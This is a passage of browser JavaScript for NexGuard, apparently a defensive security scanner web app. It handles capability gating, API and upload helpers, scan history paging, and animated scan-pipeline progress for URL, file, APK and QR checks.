  const apkScanOn = uploadsAllowed && Boolean(capabilities.apkScan);
  const cloudFileConsent = Boolean(capabilities.hostedRuntime && capabilities.externalProviders?.metadefender?.configured);
  if ($('#fileCloudConsentRow')) $('#fileCloudConsentRow').hidden = !cloudFileConsent;
  if ($('#apkCloudConsentRow')) $('#apkCloudConsentRow').hidden = !cloudFileConsent;
  const qrScanOn = confirmed && Boolean(capabilities.qrScan);
  const uploadsOff = !fileScanOn || !apkScanOn;
  const complaintsOff = !capabilities.complaintsSubmit;
  if (banner) {
    if (isStatic) {
      banner.hidden = false;
      banner.innerHTML = '<span class="note-mark">i</span><p><strong>Static Vercel demo:</strong> Binary file/APK uploads are disabled here (0 MB; no scanning backend or durable storage). Live URL/QR scans, accounts, and saved complaint tracking are also disabled. You can still prepare, copy, and download plain-text incident drafts locally or open <code>?preview</code> for sample scan reports. Run NexGuard locally via <code>start_nexguard.bat</code> for local static checks.</p>';
    } else if (!confirmed) {
      banner.hidden = false;
      banner.innerHTML = '<span class="note-mark">i</span><p><strong>Backend capabilities unconfirmed:</strong> File and APK uploads fail closed until <code>/api/health</code> confirms the active backend policy.</p>';
    } else if (uploadsOff || complaintsOff) {
      banner.hidden = false;
      const disabledParts = [
        uploadsOff ? 'file/APK binary uploads' : '',
        complaintsOff ? 'server-side complaint saving' : ''
      ].filter(Boolean).join(' and ');
      banner.innerHTML = `<span class="note-mark">i</span><p><strong>Hosted capability limits:</strong> ${escapeHTML(disabledParts)} disabled in this hosted deployment. Run NexGuard locally (<code>start_nexguard.bat</code>) for local YARA and APK static checks.</p>`;
    } else {
      banner.hidden = true;
      banner.replaceChildren();
    }
  }
  const toggleBtn = (selector, enabled, disabledLabel) => {
    const btn = $(selector);
    if (!btn) return;
    if (!btn.dataset.enabledMarkup) btn.dataset.enabledMarkup = btn.innerHTML;
    btn.disabled = !enabled;
    if (!enabled) btn.textContent = disabledLabel;
    else if (!state.busy) btn.innerHTML = btn.dataset.enabledMarkup;
  };
  toggleBtn('#scanFileButton', fileScanOn, isStatic || !confirmed ? 'Local backend required for file scan' : 'File uploads disabled in hosted mode');
  toggleBtn('#analyzeApkButton', apkScanOn, isStatic || !confirmed ? 'Local backend required for APK scan' : 'APK uploads disabled in hosted mode');
  toggleBtn('#checkUrlButton', capabilities.urlScan, 'Backend required for URL scan');
  toggleBtn('#scanQrImageButton', qrScanOn, 'Backend required for QR checks');
  if ($('#startQrCameraButton')) $('#startQrCameraButton').disabled = !qrScanOn;
  if ($('#fileInput')) $('#fileInput').disabled = !fileScanOn;
  if ($('#apkInput')) $('#apkInput').disabled = !apkScanOn;
  if ($('#qrInput')) $('#qrInput').disabled = !qrScanOn;
  if ($('#accountSubmitButton')) $('#accountSubmitButton').disabled = !capabilities.accounts;
  if ($('#forgotPasswordLink')) $('#forgotPasswordLink').hidden = !capabilities.accounts || state.accountMode === 'register';
  if ($('#supportSubmitButton')) $('#supportSubmitButton').disabled = !capabilities.support;
  if ($('#trackSubmitButton')) $('#trackSubmitButton').disabled = !capabilities.complaintsSubmit;
  const limitLabel = uploadsAllowed ? `${maxMb} MB` : (isStatic ? '0 MB (Disabled in hosted view)' : 'Unconfirmed (0 MB)');
  if ($('#fileDropLimit')) {
    $('#fileDropLimit').innerHTML = uploadsAllowed
      ? `Maximum file size: <strong>${escapeHTML(limitLabel)}</strong>`
      : `Binary file uploads: <strong>${escapeHTML(limitLabel)}</strong>`;
  }
  if ($('#fileMetaLimit')) $('#fileMetaLimit').textContent = limitLabel;
  if ($('#apkMetaLimit')) $('#apkMetaLimit').textContent = limitLabel;
  if ($('#apkDropLimit')) {
    $('#apkDropLimit').innerHTML = uploadsAllowed
      ? `Maximum APK size: <strong>${escapeHTML(limitLabel)}</strong>`
      : `APK uploads: <strong>${escapeHTML(limitLabel)}</strong>`;
  }
  if ($('#qrDropLimit')) {
    $('#qrDropLimit').innerHTML = qrScanOn
      ? 'Maximum image size: <strong>8 MB</strong> (decoded in this browser; never uploaded)'
      : 'QR checks require a confirmed backend; QR images are never uploaded.';
  }
  if ($('#fileLimitFinePrint')) {
    const ceiling = Number(capabilities.maxUploadCeilingMb) || 100;
    $('#fileLimitFinePrint').textContent = uploadsAllowed
      ? `The backend runs static checks and deletes temporary uploads after scanning. Active limit: ${limitLabel} (hard ceiling: ${ceiling} MB; subject to host memory, disk, and scan-time limits).`
      : 'Binary file and APK uploads are disabled unless a confirmed local backend is active (0 MB in static/Vercel views).';
  }
  const extProviders = capabilities.externalProviders;
  if (extProviders) {
    const names = [];
    if (extProviders.safeBrowsing?.configured) names.push('Google Safe Browsing');
    if (extProviders.phishtank?.configured) names.push('PhishTank');
    if (extProviders.rdap?.configured) names.push('RDAP (domain age)');
    const unconfigured = [];
    if (!extProviders.safeBrowsing?.configured) unconfigured.push('Google Safe Browsing');
    if (!extProviders.phishtank?.configured) unconfigured.push('PhishTank');
    const localNote = extProviders.localBlocklist?.configured
      ? `Local threat feed loaded (${Number(extProviders.localBlocklist.count) || 0} entries).`
      : 'Local threat feed is not loaded.';
    const providerText = `External lookups run only after you opt in. Configured providers: ${names.length ? names.join(', ') : 'None'}${unconfigured.length ? ` (not configured: ${unconfigured.join(', ')})` : ''}. ${localNote}`;
    if ($('#urlProviderStatusHint')) $('#urlProviderStatusHint').textContent = providerText;
    if ($('#qrProviderStatusHint')) $('#qrProviderStatusHint').textContent = providerText;
  } else if (isStatic) {
    if ($('#urlProviderStatusHint')) $('#urlProviderStatusHint').textContent = 'Static demo mode: live URL lookups and local threat lists are disabled here. Run NexGuard locally via start_nexguard.bat for URL inspection.';
    if ($('#qrProviderStatusHint')) $('#qrProviderStatusHint').innerHTML = 'Static demo mode: live QR URL checks need a configured backend. Images remain in your browser and are never uploaded. <a class="text-link" href="#privacy" data-route="privacy">Privacy &amp; QR policy →</a>';
  }
  const setCapNote = (sel, enabled, msg) => {
    const node = $(sel);
    if (!node) return;
    node.hidden = enabled;
    node.textContent = enabled ? '' : msg;
  };
  setCapNote('#accountCapabilityNote', Boolean(capabilities.accounts), 'Accounts and login are disabled in static demo mode (no server database configured).');
  setCapNote('#supportCapabilityNote', Boolean(capabilities.support), 'Support message saving is disabled in static demo mode. Use the draft builder on the left to download a local report.');
  setCapNote('#feedbackCapabilityNote', Boolean(capabilities.feedback), 'Feedback storage and aggregate metrics are disabled in static demo mode.');
  const adminPanel = $('.complaint-admin-panel');
  if (adminPanel) adminPanel.hidden = !capabilities.complaintsSubmit;
  if (!fileScanOn && $('#fileResult') && $('#fileResult').hidden && (isStatic || confirmed)) {
    renderResultError('FILE', 'File uploads are disabled in this hosted view (0 MB; there is no scanning backend or durable disk).', {
      error_code: 'BINARY_UPLOADS_DISABLED',
      next_actions: [
        'Run NexGuard locally on your computer with start_nexguard.bat for YARA, archive, and macro checks.',
        'Or open ?preview in the address bar to inspect sample report layouts.'
      ]
    });
  }
  if (!apkScanOn && $('#apkResult') && $('#apkResult').hidden && (isStatic || confirmed)) {
    renderResultError('APK', 'APK uploads are disabled in this hosted view (0 MB).', {
      error_code: 'BINARY_UPLOADS_DISABLED',
      next_actions: [
        'Run NexGuard locally on your computer with start_nexguard.bat for static Androguard and YARA APK analysis.'
      ]
    });
  }
  if (!capabilities.complaintsSubmit) {
    setFormError('#trackError', 'Server-side complaint saving and tracking are disabled when no durable database is configured. Use the draft builder on the left to copy or download your report locally.');
  }
}
const statusText = s => ({ threat_detected: 'Threat detected', warnings_found: 'Warning signs found', no_detection: 'No detection', inconclusive: 'Could not confirm', scan_error: 'Scan failed', qr_non_url: 'QR decoded (non-URL)' }[s] || s);
const BACKEND_DOWN = API_BASE ? `Cannot reach the NexGuard backend at ${API_BASE}.` : 'No NexGuard backend API is configured for this static deployment.';
function backendDownError() {
  if (!API_BASE) {
    return Object.assign(new Error(BACKEND_DOWN), {
      network: true,
      error_code: 'BACKEND_UNCONFIGURED',
      next_actions: [
        'This static Vercel site disables uploads, live URL lookups, and server complaint storage unless a durable backend is configured.',
        'Run NexGuard locally with start_nexguard.bat and open http://127.0.0.1:8000 for full scanning.'
      ]
    });
  }
  const isCrossOriginLocal = location.protocol === 'file:' || location.origin !== API_BASE;
  return Object.assign(new Error(BACKEND_DOWN), {
    network: true,
    error_code: 'BACKEND_UNREACHABLE',
    next_actions: [
      `Expected API base URL: ${API_BASE}`,
      isCrossOriginLocal
        ? 'You opened the frontend outside the backend origin (file:// or a separate local server); browser CORS blocks requests unless ALLOWED_ORIGIN is configured.'
        : 'Start the backend using start_nexguard.bat (or run "python main.py" inside NexGuard/Backend).',
      'Open http://127.0.0.1:8000 in your browser for the full backend-served workspace.'
    ]
  });
}
async function apiRequest(path, options = {}) {
  if (!API_BASE) {
    const err = backendDownError();
    toast(err.message);
    throw err;
  }
  let response;
  try { response = await fetch(`${API_BASE}${path}`, { ...options, credentials: 'include' }); }
  catch { const error = backendDownError(); toast(BACKEND_DOWN); throw error; }
  let data;
  try { data = await response.json(); } catch { throw Object.assign(new Error('The server sent an answer we could not read. Please try again later.'), { status: response.status }); }
  if (!response.ok) {
    const message = typeof data?.error === 'string' && !/[\\/]|Traceback|File ".*", line \d+/i.test(data.error) ? data.error : response.status === 429 ? 'Too many attempts. Please wait a minute and try again.' : response.status === 400 ? 'Please check the information and try again.' : 'The request could not be completed. Please try again.';
    throw Object.assign(new Error(message), {
      status: response.status,
      error_code: data?.error_code || null,
      diagnostics_id: data?.diagnostics_id || null,
      next_action: data?.next_action || null,
      next_actions: Array.isArray(data?.next_actions) ? data.next_actions : null,
      codes: Array.isArray(data?.codes) ? data.codes : null
    });
  }
  return data;
}
function apiUpload(path, formData, onProgress, headers = {}) {
  return new Promise((resolve, reject) => {
    if (!API_BASE) { const error = backendDownError(); toast(error.message); reject(error); return; }
    const xhr = new XMLHttpRequest();
    xhr.open('POST', `${API_BASE}${path}`);
    xhr.withCredentials = true;
    xhr.timeout = 60000;
    Object.entries(headers).forEach(([name, value]) => xhr.setRequestHeader(name, value));
    xhr.upload.addEventListener('progress', event => {
      if (event.lengthComputable && event.total > 0) onProgress(Math.round(event.loaded / event.total * 100));
    });
    xhr.addEventListener('error', () => reject(Object.assign(new Error(BACKEND_DOWN), { network: true })));
    xhr.addEventListener('timeout', () => reject(Object.assign(new Error('The scan request timed out. Please try again.'), { network: true, error_code: 'UPLOAD_TIMEOUT' })));
    xhr.addEventListener('abort', () => reject(Object.assign(new Error('The upload was cancelled.'), { error_code: 'UPLOAD_ABORTED' })));
    xhr.addEventListener('load', () => {
      let data;
      try { data = JSON.parse(xhr.responseText); } catch { reject(Object.assign(new Error('BAD_JSON'), { status: xhr.status })); return; }
      if (xhr.status < 200 || xhr.status >= 300) {
        reject(Object.assign(new Error(typeof data?.error === 'string' ? data.error : 'The request could not be completed.'), { status: xhr.status, error_code: data?.error_code || null }));
        return;
      }
      resolve(data);
    });
    xhr.send(formData);
  });
}
function uploadProgressMarkup(label) {
  return `<div class="upload-progress"><div class="upload-progress-head"><span>${label}</span><span class="upload-progress-value">0%</span></div><div class="progress-track" role="progressbar" aria-label="Upload progress" aria-valuemin="0" aria-valuemax="100" aria-valuenow="0"><span></span></div><div class="upload-progress-status" role="status" aria-live="polite">Preparing upload…</div></div>`;
}
function updateUploadProgress(el, percent) {
  const bar = el.querySelector('[role="progressbar"]');
  if (!bar) return;
  bar.setAttribute('aria-valuenow', String(percent));
  bar.querySelector('span').style.width = `${percent}%`;
  el.querySelector('.upload-progress-value').textContent = `${percent}%`;
  el.querySelector('.upload-progress-status').textContent = percent >= 100 ? 'Upload complete. Waiting for scan results…' : `Uploading file: ${percent}%`;
}
function friendlyError(err) {
  if (err.message === 'BAD_JSON') return 'The server sent an answer we could not read. Please try again later.';
  if (err.error_code === 'USERNAME_TAKEN') return 'That username is already in use. Choose a different username and try again.';
  if (err.error_code === 'EMAIL_ALREADY_REGISTERED') return 'This email already has a NexGuard account. Log in or use password reset.';
  if (err.status === 409) return err.message || 'Those account details are already in use. Check the email and username, then try again.';
  if (err.status === 413) {
    if (err.error_code === 'QR_IMAGE_TOO_LARGE' || (typeof err.message === 'string' && err.message.trim())) {
      return err.message;
    }
    const cap = Number(capabilities.maxUploadMb) || 0;
    return cap > 0 ? `This file is too large. The limit is ${cap} MB.` : 'This upload exceeds the server size limit.';
  }
  if (err.status === 429) return err.message || 'Too many requests. Please wait a moment and try again.';
  if (err.network) return BACKEND_DOWN;
  if (err.status === 503 && ['EMAIL_NOT_CONFIGURED', 'EMAIL_DELIVERY_FAILED', 'PERSISTENCE_UNAVAILABLE'].includes(err.error_code)) {
    return err.message || 'This service is temporarily unavailable. Please try again later.';
  }
  if (err.status >= 500) {
    const reference = /^[A-Z]{2,5}-[A-F0-9]{10}$/.test(err.diagnostics_id || '')
      ? ` Reference: ${err.diagnostics_id}.` : '';
    return `The server had a problem. Please try again later.${reference}`;
  }
  if (err.status) return err.message;
  return 'We cannot reach the NexGuard server. Make sure it is running, then try again.';
}
function historyStatusForScan(s) {
  if (s.status === 'no_detection') {
    if (Array.isArray(s.indicators) && s.indicators.length > 0) return 'Warning signs found';
    if (s.partial_result) return 'Partial (no detection)';
  }
  return statusText(s.status);
}
async function loadServerHistory({ append = false, announce = true } = {}) {
  if (!state.user) { renderHistory(); if (announce) $('#historyLive').textContent = 'Showing scan history from this browser tab.'; return; }
  if (state.historyLoading) return;
  state.historyLoading = true;
  if (!append) showHistorySkeleton();
  else { const b = $('#loadMoreHistoryButton'); b.disabled = true; b.textContent = 'Loading…'; }
  try {
    const offset = append ? state.historyOffset : 0;
    const d = await apiRequest(`/api/scans?limit=30&offset=${offset}`);
    const page = (Array.isArray(d.scans) ? d.scans : []).map(s => ({ scanId: s.scan_id, name: s.target_name, type: s.target_type === 'URL' ? 'URL' : s.target_type === 'APK' ? 'APK' : s.target_type === 'QR' ? 'QR' : getExtension(s.target_name), targetType: s.target_type, externalConsented: s.external_lookups ? Boolean(s.external_lookups.consented) : null, status: historyStatusForScan(s), rawStatus: s.status, riskLevel: s.risk_level || (s.status === 'threat_detected' ? 'HIGH' : 'UNDETERMINED'), sha256: s.sha256 || '', scannedAt: s.scanned_at || '', partialResult: Boolean(s.partial_result), coverage: s.coverage || null, indicators: Array.isArray(s.indicators) ? s.indicators : [], time: new Date(s.last_seen_at).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' }) }));
    state.history = append ? [...state.history, ...page] : page;
    state.historyOffset = offset + page.length;
    state.historyHasMore = Boolean(d.has_more);
    renderHistory();
    $('#historyTable').removeAttribute('aria-busy');
    if (announce) $('#historyLive').textContent = append ? `Loaded ${page.length} more scans.` : `Loaded ${page.length} saved scans.`;
  } catch (err) {
    $('#historyTable').removeAttribute('aria-busy');
    if (!append) renderHistory();
    $('#historyLive').textContent = 'Could not refresh saved scan history.';
    throw err;
  } finally {
    state.historyLoading = false;
    const b = $('#loadMoreHistoryButton'); if (b) { b.disabled = false; b.textContent = 'Load more'; }
  }
}

$('#refreshHistoryButton')?.addEventListener('click', async () => {
  const button = $('#refreshHistoryButton'); button.disabled = true; button.setAttribute('aria-busy', 'true'); button.innerHTML = '<span class="button-spinner" aria-hidden="true"></span>Refreshing…';
  try { await loadServerHistory(); }
  catch (err) { toast(friendlyError(err)); }
  finally { button.disabled = false; button.removeAttribute('aria-busy'); button.textContent = 'Refresh'; }
});
$('#loadMoreHistoryButton')?.addEventListener('click', () => loadServerHistory({ append: true }).catch(err => toast(friendlyError(err))));
const historySentinel = $('#historyMoreSentinel');
if (historySentinel && 'IntersectionObserver' in window) {
  const historyObserver = new IntersectionObserver(entries => {
    if (entries.some(entry => entry.isIntersecting) && state.route === 'history' && state.user && state.historyHasMore && !state.historyLoading) {
      loadServerHistory({ append: true }).catch(err => toast(friendlyError(err)));
    }
  }, { rootMargin: '180px' });
  historyObserver.observe(historySentinel);
}
const historyScroll = $('.history-panel .table-scroll');
if (historyScroll) {
  let touchStartY = 0;
  historyScroll.addEventListener('touchstart', event => { if (historyScroll.scrollTop <= 0) touchStartY = event.touches[0]?.clientY || 0; }, { passive: true });
  historyScroll.addEventListener('touchmove', event => { const y = event.touches[0]?.clientY || 0; if (touchStartY && y - touchStartY > 10 && historyScroll.scrollTop <= 0) event.preventDefault(); }, { passive: false });
  historyScroll.addEventListener('touchend', event => {
    const endY = event.changedTouches[0]?.clientY || 0;
    if (touchStartY && endY - touchStartY > 72 && historyScroll.scrollTop <= 0 && state.route === 'history') $('#refreshHistoryButton')?.click();
    touchStartY = 0;
  }, { passive: true });
}
const SCAN_PIPELINE_TILES = {
  URL: [
    { pct: 0, label: 'Input', icon: 'upload', a: '#0284c7', b: '#38bdf8', caption: 'Reading input safely…' },
    { pct: 14, label: 'Parse', icon: 'check', a: '#15803d', b: '#22c55e', caption: 'Parsing scheme & hostname…' },
    { pct: 29, label: 'HTTPS check', icon: 'lock', a: '#b45309', b: '#f59e0b', caption: 'Inspecting HTTPS & redirects…' },
    { pct: 43, label: 'Patterns', icon: 'link', a: '#0369a1', b: '#38bdf8', caption: 'Checking lookalikes & phishing patterns…' },
    { pct: 57, label: 'Risk Engine', icon: 'shield', a: '#0f766e', b: '#14b8a6', caption: 'Computing indicators…' },
    { pct: 71, label: 'Report', icon: 'report', a: '#4f46e5', b: '#6366f1', caption: 'Building report…' },
    { pct: 86, label: 'History DB', icon: 'db', a: '#16a34a', b: '#4ade80', caption: 'Recording scan summary…' }
  ],
  FILE: [
    { pct: 0, label: 'Input', icon: 'upload', a: '#0284c7', b: '#38bdf8', caption: 'Reading file bytes safely…' },
    { pct: 14, label: 'SHA-256', icon: 'check', a: '#15803d', b: '#22c55e', caption: 'Computing SHA-256 fingerprint…' },
    { pct: 29, label: 'Structure', icon: 'lock', a: '#b45309', b: '#f59e0b', caption: 'Checking magic bytes & archives…' },
    { pct: 43, label: 'YARA Rules', icon: 'link', a: '#0369a1', b: '#38bdf8', caption: 'Applying static YARA rules…' },
    { pct: 57, label: 'Risk Engine', icon: 'shield', a: '#0f766e', b: '#14b8a6', caption: 'Computing indicators…' },
    { pct: 71, label: 'Report', icon: 'report', a: '#4f46e5', b: '#6366f1', caption: 'Building report…' },
    { pct: 86, label: 'History DB', icon: 'db', a: '#16a34a', b: '#4ade80', caption: 'Recording scan metadata…' }
  ],
  APK: [
    { pct: 0, label: 'Input', icon: 'upload', a: '#0284c7', b: '#38bdf8', caption: 'Reading APK safely (no install)…' },
    { pct: 14, label: 'SHA-256', icon: 'check', a: '#15803d', b: '#22c55e', caption: 'Hashing Android package…' },
    { pct: 29, label: 'Manifest', icon: 'lock', a: '#b45309', b: '#f59e0b', caption: 'Inspecting manifest & signing cert…' },
    { pct: 43, label: 'Permissions', icon: 'link', a: '#0369a1', b: '#38bdf8', caption: 'Auditing permissions & YARA…' },
    { pct: 57, label: 'Risk Engine', icon: 'shield', a: '#0f766e', b: '#14b8a6', caption: 'Computing indicators…' },
    { pct: 71, label: 'Report', icon: 'report', a: '#4f46e5', b: '#6366f1', caption: 'Building report…' },
    { pct: 86, label: 'History DB', icon: 'db', a: '#16a34a', b: '#4ade80', caption: 'Recording package summary…' }
  ],
  QR: [
    { pct: 0, label: 'Payload', icon: 'upload', a: '#0284c7', b: '#38bdf8', caption: 'Isolating decoded QR text…' },
    { pct: 14, label: 'Parse', icon: 'check', a: '#15803d', b: '#22c55e', caption: 'Parsing URI & scheme…' },
    { pct: 29, label: 'Safety check', icon: 'lock', a: '#b45309', b: '#f59e0b', caption: 'Inspecting link without visiting…' },
    { pct: 43, label: 'Patterns', icon: 'link', a: '#0369a1', b: '#38bdf8', caption: 'Applying phishing rules…' },
    { pct: 57, label: 'Risk Engine', icon: 'shield', a: '#0f766e', b: '#14b8a6', caption: 'Computing indicators…' },
    { pct: 71, label: 'Report', icon: 'report', a: '#4f46e5', b: '#6366f1', caption: 'Building report…' },
    { pct: 86, label: 'History DB', icon: 'db', a: '#16a34a', b: '#4ade80', caption: 'Recording scan summary…' }
  ]
};
function pipelineTileSvg(icon) {
  switch (icon) {
    case 'upload': return '<svg class="ui-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 16V4m0 0-4 4m4-4 4 4M4 17v2a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2v-2"/></svg>';
    case 'check': return '<svg class="ui-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="m5 12 4.5 4.5L19 7"/></svg>';
    case 'lock': return '<svg class="ui-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="5" y="11" width="14" height="9" rx="2"/><path d="M8 11V8a4 4 0 1 1 8 0v3"/></svg>';
    case 'link': return '<svg class="ui-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M10 13a5 5 0 0 0 7.54.54l2.92-2.92a5 5 0 0 0-7.07-7.07L11.7 5.2"/><path d="M14 11a5 5 0 0 0-7.54-.54L3.54 13.4a5 5 0 0 0 7.07 7.07l1.68-1.68"/></svg>';
    case 'shield': return '<svg class="ui-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 3 4 6v6c0 5 3.5 8.5 8 10 4.5-1.5 8-5 8-10V6l-8-3Z"/><path d="m9 12 2 2 4-4"/></svg>';
    case 'report': return '<svg class="ui-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M6 3h9l4 4v14H6z"/><path d="M15 3v4h4M9 13h6M9 17h4"/></svg>';
    default: return '<svg class="ui-icon" viewBox="0 0 24 24" aria-hidden="true"><ellipse cx="12" cy="6" rx="7" ry="3"/><path d="M5 6v6c0 1.66 3.13 3 7 3s7-1.34 7-3V6M5 12v6c0 1.66 3.13 3 7 3s7-1.34 7-3v-6"/></svg>';
  }
}
const SCAN_MOTION_DURATION_MS = 7500;
function buildScanMotionMarkup(kind, heading) {
  const tiles = SCAN_PIPELINE_TILES[kind] || SCAN_PIPELINE_TILES.FILE;
  const deck = tiles.map((t, i) => `
    <div class="scan-tile${i === 0 ? ' is-active' : ''}" data-tile-idx="${i}" style="--tile-a:${t.a};--tile-b:${t.b}">
      <div class="scan-tile-icon" aria-hidden="true">
        ${pipelineTileSvg(t.icon)}
        <span class="scan-tile-check">✓</span>
      </div>
      <span class="scan-tile-label">${escapeHTML(t.label)}</span>
      <span class="scan-tile-pct">${t.pct}%</span>
    </div>`).join('');
  return `<div class="rp-busy scan-motion-stage" role="status" aria-live="polite">
    <h2 class="scan-target-title">${escapeHTML(heading)}</h2>
    <div class="scan-pct">0%</div>
    <div class="scan-deck-stage" aria-hidden="true">
      <div class="scan-deck-grid">${deck}</div>
    </div>
    <p class="scan-pipeline-caption">Backend pipeline, step by step</p>
    <div class="scan-wave-track" aria-hidden="true"><span></span></div>
    <div class="scan-motion-footer">
      <p class="scan-stage-detail">${escapeHTML(tiles[0].caption)}</p>
      <button type="button" class="scan-skip-btn" hidden>View result now</button>
    </div>
  </div>`;
}
function stopScanStageTicker(el) {
  if (el && el._scanMotionStop) {
    el._scanMotionStop();
    el._scanMotionStop = null;
  }
}
function startScanMotionReel(el, kind) {
  stopScanStageTicker(el);
  if (reduceMotion()) {
    return { markBackendReady() {}, waitForReel: () => Promise.resolve(), stop() {} };
  }
  const tiles = SCAN_PIPELINE_TILES[kind] || SCAN_PIPELINE_TILES.FILE;
  const startAt = performance.now();
  let rafId = 0;
  let lastIdx = 0;
  let stopped = false;
  let resolveReel = () => {};
  const donePromise = new Promise(resolve => { resolveReel = resolve; });

  const syncDeck = activeIdx => {
    el.querySelectorAll('.scan-tile').forEach((node, i) => {
      node.classList.toggle('is-done', i < activeIdx);
      node.classList.toggle('is-active', i === activeIdx);
    });
  };

  const finish = () => {
    if (stopped) return;
    stopped = true;
    if (rafId) { cancelAnimationFrame(rafId); rafId = 0; }
    el._scanMotionStop = null;
    resolveReel();
  };
  el._scanMotionStop = finish;

  const skipBtn = el.querySelector('.scan-skip-btn');
  if (skipBtn) skipBtn.addEventListener('click', finish, { once: true });

  const stepFrame = now => {
    if (stopped) return;
    const elapsed = Math.min(SCAN_MOTION_DURATION_MS, Math.max(0, now - startAt));
    const pct = Math.min(100, (elapsed / SCAN_MOTION_DURATION_MS) * 100);
    const bar = el.querySelector('.scan-wave-track span');
    const pctEl = el.querySelector('.scan-pct');
    const detailEl = el.querySelector('.scan-stage-detail');
    if (!bar || !pctEl || !detailEl) { finish(); return; }

    bar.style.width = `${pct.toFixed(1)}%`;
    pctEl.textContent = `${Math.round(pct)}%`;

    let idx = 0;
    for (let i = tiles.length - 1; i >= 0; i--) {
      if (pct >= tiles[i].pct) { idx = i; break; }
    }
    if (idx !== lastIdx) {
      lastIdx = idx;
      detailEl.textContent = tiles[idx].caption;
      syncDeck(idx);
    }

    if (elapsed >= SCAN_MOTION_DURATION_MS) {
      pctEl.textContent = '100%';
      syncDeck(tiles.length);
      finish();
      return;
    }
    rafId = requestAnimationFrame(stepFrame);
  };
  rafId = requestAnimationFrame(stepFrame);

  return {
    markBackendReady() {
      if (!stopped && skipBtn) skipBtn.hidden = false;
    },
    waitForReel: () => donePromise,
    stop: finish
  };
}
async function serverCheck(o) {
  const el = o.resultEl;
  setBusyUI(true);
  let reel = null;
  try {
    el.hidden = false; el.dataset.tone = 'idle';
    const targetLabel = o.url || o.name || (o.kind === 'APK' ? 'APK package' : 'file');
    const heading = `Analyzing ${targetLabel}`;
    el.innerHTML = buildScanMotionMarkup(o.kind, heading);
    reel = startScanMotionReel(el, o.kind);
    if (typeof el.scrollIntoView === 'function') {
      el.scrollIntoView({ behavior: reduceMotion() ? 'auto' : 'smooth', block: 'nearest' });
    }
    let data;
    if (o.kind === 'URL') data = await apiRequest('/api/scan/url', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ url: o.url, allow_external_lookups: o.allowExternalLookups === true }) });
    else { const fd = new FormData(); fd.append('file', o.file, o.file.name); fd.append('allow_external_lookups', o.allowExternalLookups === true ? 'true' : 'false'); fd.append('allow_file_sharing', o.allowFileSharing === true ? 'true' : 'false'); el.insertAdjacentHTML('beforeend', uploadProgressMarkup('Sending file securely')); const hosted = capabilities.hostedRuntime === true; data = await apiUpload(`/api/scan/${o.kind === 'APK' ? 'apk' : 'file'}`, hosted ? o.file : fd, value => updateUploadProgress(el, value), hosted ? { 'Content-Type': 'application/octet-stream', 'X-NexGuard-Filename': encodeURIComponent(o.file.name), 'X-NexGuard-File-Consent': o.allowFileSharing === true ? 'true' : 'false' } : {}); }
    reel.markBackendReady();
    await reel.waitForReel();
    renderResult(o.kind, data);
    if (state.user) { try { await loadServerHistory(); } catch (err) { if (!err.network) toast(friendlyError(err)); } }
    else addHistory(o.name, o.histType, historyStatusForScan(data), data.risk_level, { externalConsented: data.external_lookups ? Boolean(data.external_lookups.consented) : null });
  } catch (err) { if (reel) reel.stop(); stopScanStageTicker(el); renderResultError(o.kind, friendlyError(err), err); }
  finally { if (reel) reel.stop(); stopScanStageTicker(el); setBusyUI(false); if ($('#fileCloudConsent')) $('#fileCloudConsent').checked = false; if ($('#apkCloudConsent')) $('#apkCloudConsent').checked = false; }
}
window.addEventListener('nexguard:retry', e => $({ FILE: '#scanFileButton', URL: '#checkUrlButton', APK: '#analyzeApkButton', QR: '#scanQrImageButton' }[e.detail.kind])?.click());

async function startCheck(o) {
  if (state.busy) return;
  return serverCheck(o);
}

$('#scanFileButton').addEventListener('click', () => {
  const file = state.chosenFile;
  if (!file) { toast('Choose a supported file first.'); return; }
  if (!validateSelectedFile(file, 'general')) return;
  const cloud = $('#fileCloudConsentRow') && !$('#fileCloudConsentRow').hidden;
  if (cloud && !$('#fileCloudConsent').checked) { toast('Confirm file sharing before using the hosted scanner.'); return; }
  startCheck({ resultEl: $('#fileResult'), kind: 'FILE', file, name: file.name, size: file.size, histType: getExtension(file.name), allowExternalLookups: false, allowFileSharing: cloud && $('#fileCloudConsent').checked });
});

$('#checkUrlButton').addEventListener('click', () => {
  if (!capabilities.urlScan) { toast('URL scanning requires a configured NexGuard backend.'); return; }
  const input = $('#urlInput'); let value = input.value.trim();
  if ((value.match(/:\/\//g) || []).length > 1 || /[\[\](){}]/.test(value)) {
    toast('That does not look like one complete website address. Paste only one link, for example https://example.com'); input.focus(); return;
  }
  if (value && !/^[a-z][a-z0-9+.-]*:\/\//i.test(value)) { value = 'https://' + value; input.value = value; }   // allow example.com without https://
  if (!value) { toast('Enter a URL first.'); input.focus(); return; }
  let parsed;
  try { parsed = new URL(value); } catch { toast('Enter a complete URL, for example https://example.com'); input.focus(); return; }
  if (!['http:', 'https:'].includes(parsed.protocol)) { toast('Only HTTP and HTTPS URLs are accepted.'); return; }
  // Never fetch or visit the URL from the frontend.
  startCheck({ resultEl: $('#urlResult'), kind: 'URL', url: value, allowExternalLookups: false, name: parsed.hostname, size: 0, histType: 'URL' });
});

$('#analyzeApkButton').addEventListener('click', () => {
  const file = state.chosenApk;
  if (!file) { toast('Choose an APK file first.'); return; }
  if (!validateSelectedFile(file, 'apk')) return;
  const cloud = $('#apkCloudConsentRow') && !$('#apkCloudConsentRow').hidden;
  if (cloud && !$('#apkCloudConsent').checked) { toast('Confirm APK sharing before using the hosted scanner.'); return; }
  startCheck({ resultEl: $('#apkResult'), kind: 'APK', file, name: file.name, size: file.size, histType: 'APK', allowExternalLookups: false, allowFileSharing: cloud && $('#apkCloudConsent').checked });
});

/* ---- Result page for REAL backend answers. Not shown until the backend calls NexGuard.showResult(). ---- */
const RESULT_EL = { FILE: '#fileResult', URL: '#urlResult', APK: '#apkResult', QR: '#qrResult', HISTORY: '#historyDetailResult' };
const ENGINE_STATUS_LABEL = {
  completed: 'No detection',
  warning_found: 'Detected / Warning',
  unavailable: 'Unavailable',
  timed_out: 'Timed out',
  failed: 'Failed / Inconclusive',
  not_run: 'Not run',
  cached: 'Cached result',
